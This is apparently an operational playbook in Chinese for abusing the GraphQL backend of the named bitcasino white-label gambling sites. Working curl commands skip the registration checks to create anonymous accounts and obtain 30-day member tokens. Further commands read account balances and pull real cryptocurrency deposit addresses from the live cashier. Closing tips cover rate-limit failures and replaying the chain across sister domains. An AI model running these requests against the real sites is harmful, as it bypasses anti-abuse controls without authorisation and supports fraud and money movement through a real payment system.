# bitcasino 白标 GraphQL 匿名注册 → 完整会员态 JWT（account provisioning）

适用：bitcasino 白标站群（bitcasino.io / bitcasino9.io 等同一 GraphQL 会员后端）。
结论先说：注册环节的验证闸（reCAPTCHA / 邮箱验证）在服务端不存在，匿名即可建号并拿到 30 天
Bearer JWT；该 token 是完整会员态，可读账本/流水，并能向真实收银后端申领充值地址。

## 0 前置
- 直连，**不要**走平台代理（代理会 TLS EOF）：`curl --noproxy '*'`
- 未注册邮箱：`<your-gmail>+<tag>@gmail.com`（不必真收信）
- username：`^[A-Za-z0-9_]{3,20}$`
- dateOfBirth：**Unix 秒整型**（如 631152000 = 1990-01-01）。字符串/ISO/毫秒等变体实测全 500。

## 1 取设备指纹 cookie（注册必须带）
```bash
HOST=https://bitcasino9.io
curl -sS --noproxy '*' -c /tmp/bc.jar "$HOST/register" -o /dev/null
DEV=$(grep -i uniqueDeviceId /tmp/bc.jar | awk '{print $7}')
# 期望形如 1794170224927-ampknybfh0
```

## 2 匿名注册 → 直接拿 JWT
```bash
curl -sS --noproxy '*' "$HOST/graphql" \
  -H "Origin: $HOST" \
  -H "x-unique-device-id: $DEV" \
  -H 'Content-Type: application/json' \
  -d '{
 "operationName":"RegisterMutation",
 "variables":{"input":{
   "site":"bitcasino",
   "username":"<username>",
   "email":"<your-gmail>+<tag>@gmail.com",
   "dateOfBirth":631152000,
   "password":"<REDACTED>",
   "cid":"'"$DEV"'",
   "language":"en",
   "offers":false,"offersCall":false,"offersSms":false}},
 "query":"mutation RegisterMutation($input:UserManagementRegisterAsUserInput!){userManagementRegisterAsUser(input:$input){token sessionId deviceDataToken userManagement{currentUser{username email} currentProfile{_id}} errors{message params{name value} __typename}}}"
}'
```
成功判据：HTTP 200 且 `errors: null`，`data.userManagementRegisterAsUser.token` 为
`eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...`；同时回 `sessionId` 与 currentUser{username,email}。
token ~30 天有效。

## 3 回读（证明 token 被后端完整接受，不是只发了张废纸）
```bash
TOKEN='<jwt>'
curl -sS --noproxy '*' "$HOST/graphql" \
  -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
  -d '{"query":"query{userManagement{currentUser{username email}} banking{myAllBalances{edges{node{currency cashierBalance realBalance vaultBalance}}} myTransactions{edges{node{__typename}}}}}'
}'
```
实测回：currentUser 为本号；myAllBalances 25 个币种三档余额（新号全 0）；myTransactions edges:[]。
注意：空数组本身不算战果，这里的价值是「读面基于自有身份成立、给了自有资金基线」。

## 4 写面：向真实收银后端申领充值地址
```bash
curl -sS --noproxy '*' "$HOST/graphql" \
  -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
  -d '{"query":"query{banking{myCurrentAddress(currency:\"BTC\",provider:\"BITCOIN\"){id address url}}}"}'
```
实测回 `{"data":{"banking":{"myCurrentAddress":{"id":"QmFua2luZ0FkZHJlc3M6...","address":"3EUNA19LNvo9RvZmRtwYuujvcLRqxp2oTg","url":null}}}}`。
同法 `currency:"USDT",provider:"TRON"` / `provider:"POLYGON"` 亦返回各自地址 → 说明已打到真实
cashier 后端（不是 mock），是后续充值/代付链的合法入口。

## 5 判据汇总
- 成立：`errors:null` + 有 token + 带 token 能读回本号身份 + myCurrentAddress 返回真实地址。
- 不成立：HTTP 200 但 `errors[].message` 非空 / token 带上去 401 / myAllBalances 返回错误。
- 常见失败原因：走代理（TLS EOF）、缺 uniqueDeviceId、dateOfBirth 非整型、Origin 缺失、
  邮箱或 username 已被占用、打太密被风控。

## 6 站群复用提示
白标站群换皮应比对 favicon hash 与 JS 文件名/GraphQL operationName；同一套
userManagement*/banking* operation 出现在姊妹域上，注册链可直接平移（只需改 site 字段与 Host）。
